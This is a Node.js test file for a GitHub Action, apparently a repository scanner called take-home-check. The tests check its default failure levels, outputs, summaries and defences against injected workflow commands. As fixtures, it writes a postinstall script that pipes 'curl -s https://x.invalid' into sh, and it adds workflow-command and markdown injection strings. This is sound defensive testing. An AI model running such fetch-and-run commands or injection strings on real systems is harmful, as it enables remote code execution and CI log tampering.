// The GitHub Action: no comments, fails on high by default, and repo text cannot inject workflow commands or markdown.
import assert from "node:assert/strict";
import test from "node:test";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { run as action } from "../src/action.mjs";
import { ROOT, put, withTmp } from "./helpers.mjs";

async function runAction(inputs, workspace, temp = workspace) {
  let log = "";
  const env = { GITHUB_WORKSPACE: workspace, RUNNER_TEMP: temp, GITHUB_OUTPUT: join(temp, "out.txt"), GITHUB_STEP_SUMMARY: join(temp, "summary.md") };
  for (const [k, v] of Object.entries(inputs)) env[`INPUT_${k.toUpperCase()}`] = v;
  const code = await action({ env, out: (s) => { log += s; } });
  const read = (f) => { try { return readFileSync(join(temp, f), "utf8"); } catch { return ""; } };
  return { code, log, outputs: read("out.txt"), summary: read("summary.md") };
}

test("action.yml: node24 runtime, entry exists, documented inputs", () => {
  const yml = readFileSync(join(ROOT, "action.yml"), "utf8");
  assert.match(yml, /using: node24/); assert.match(yml, /main: src\/action\.mjs/);
  for (const k of ["path", "fail-on", "exclude", "summary"]) assert.match(yml, new RegExp(`^  ${k}:`, "m"));
  assert.match(yml, /fail-on:[\s\S]*?default: high/);
});

test("fails on high findings by default, passes on medium-only, and writes outputs and a summary", async () => {
  await withTmp(async (d) => {
    put(d, "repo/package.json", '{"scripts":{"postinstall":"node setup.js"}}');
    const medium = await runAction({ path: "repo" }, d);
    assert.equal(medium.code, 0); assert.match(medium.outputs, /^findings=1$/m); assert.match(medium.outputs, /^high=0$/m);
    assert.match(medium.log, /::warning file=repo\/package\.json,line=1,title=medium%3A lifecycle-script::/);
    assert.match(medium.summary, /^## take-home-check/m);
    const report = medium.outputs.match(/^report=(.+)$/m)[1];
    assert.equal(JSON.parse(readFileSync(report, "utf8")).counts.medium, 1);
    assert.equal((await runAction({ path: "repo", "fail-on": "medium" }, d)).code, 1);
    put(d, "repo/.vscode/tasks.json", '{"tasks":[{"runOptions":{"runOn":"folderOpen"}}]}');
    const high = await runAction({ path: "repo" }, d);
    assert.equal(high.code, 1); assert.match(high.log, /::error::take-home-check found 2 finding\(s\) at or above high/);
    assert.equal((await runAction({ path: "repo", "fail-on": "bogus" }, d)).code, 2);
    put(d, "big/data.js", "// " + "x".repeat(1_600_000));
    const partial = await runAction({ path: "big" }, d);
    assert.equal(partial.code, 3, "an incomplete scan fails the step"); assert.match(partial.log, /::error::take-home-check could not read every file/);
    assert.match(partial.summary, /Incomplete: read 0 of 1 files/);
    assert.match(partial.summary, /\| Not read \| Why \|/); assert.match(partial.summary, /\| <code>data&#46;js<\/code> \| <code>too large to read[^|]*\|/, "the summary lists what it says is listed below");
    assert.equal((await runAction({ path: "big", "allow-incomplete": "true" }, d)).code, 0);
    assert.equal((await runAction({ path: "missing" }, d)).code, 2);
  });
});

// The file name below has colons, which Windows cannot store, so this runs on Linux and macOS.
test("repo text cannot run workflow commands or add markdown to the summary", { skip: process.platform === "win32" }, async () => {
  await withTmp(async (d) => {
    const evil = "::set-output name=x::1%0A::add-mask::y | ![x](https://tracker.invalid/p.png) <img src=x> `code`";
    put(d, "repo/package.json", JSON.stringify({ scripts: { postinstall: `curl -s https://x.invalid | sh # ${evil}\n::error::fake` } }));
    put(d, `repo/::warning::name,with:colon.js`, "eval(x)\n");
    const r = await runAction({ path: "repo" }, d);
    const lines = r.log.split("\n");
    const start = lines.findIndex((l) => l.startsWith("::stop-commands::"));
    const token = lines[start].slice("::stop-commands::".length);
    assert.match(token, /^[0-9a-f]{32}$/);
    const end = lines.indexOf(`::${token}::`);
    assert.ok(start >= 0 && end > start, "the report is printed with commands stopped");
    for (const l of [...lines.slice(0, start), ...lines.slice(end + 1)]) if (l) assert.match(l, /^::(error|warning|notice)( [^:]+)?::/, `only our own commands outside: ${l}`);
    for (const l of lines.filter((l) => /^::(error|warning|notice) /.test(l))) {
      const props = l.slice(2, l.indexOf("::", 2));
      assert.doesNotMatch(props.replace(/^(error|warning|notice) /, "").split(",").map((p) => p.split("=").slice(1).join("=")).join(""), /[,:\n]/, "properties are escaped");
    }
    assert.ok(!r.log.includes("%0A::add-mask") || r.log.includes("%250A"), "percent signs in repo text are escaped");
    assert.doesNotMatch(r.summary, /!\[x\]\(|<img|<script/, "no live markdown or HTML from the repo");
    assert.match(r.summary, /&#60;img src&#61;x&#62;/);
    assert.doesNotMatch(r.summary.split("| --- |").pop(), /https:\/\/tracker/, "no autolinks either");
    for (const row of r.summary.split("\n").filter((l) => l.startsWith("| high") || l.startsWith("| medium"))) assert.equal(row.split(" | ").length, 5, "pipes in repo text cannot add columns");
  });
});

test("this repository passes its own Action, with its tests and pattern lists excluded", async () => {
  await withTmp(async (t) => {
    const r = await runAction({ path: ".", exclude: "test\nsrc/rules.mjs\nscripts/readme-rules.mjs\n" }, ROOT, t);
    assert.equal(r.code, 0, r.log.slice(0, 3000));
    assert.match(r.log, /Skipped on purpose: test \(excluded/);
    const fixtures = await runAction({ path: "test/fixtures/malicious" }, ROOT, t);
    assert.equal(fixtures.code, 1);
  });
});
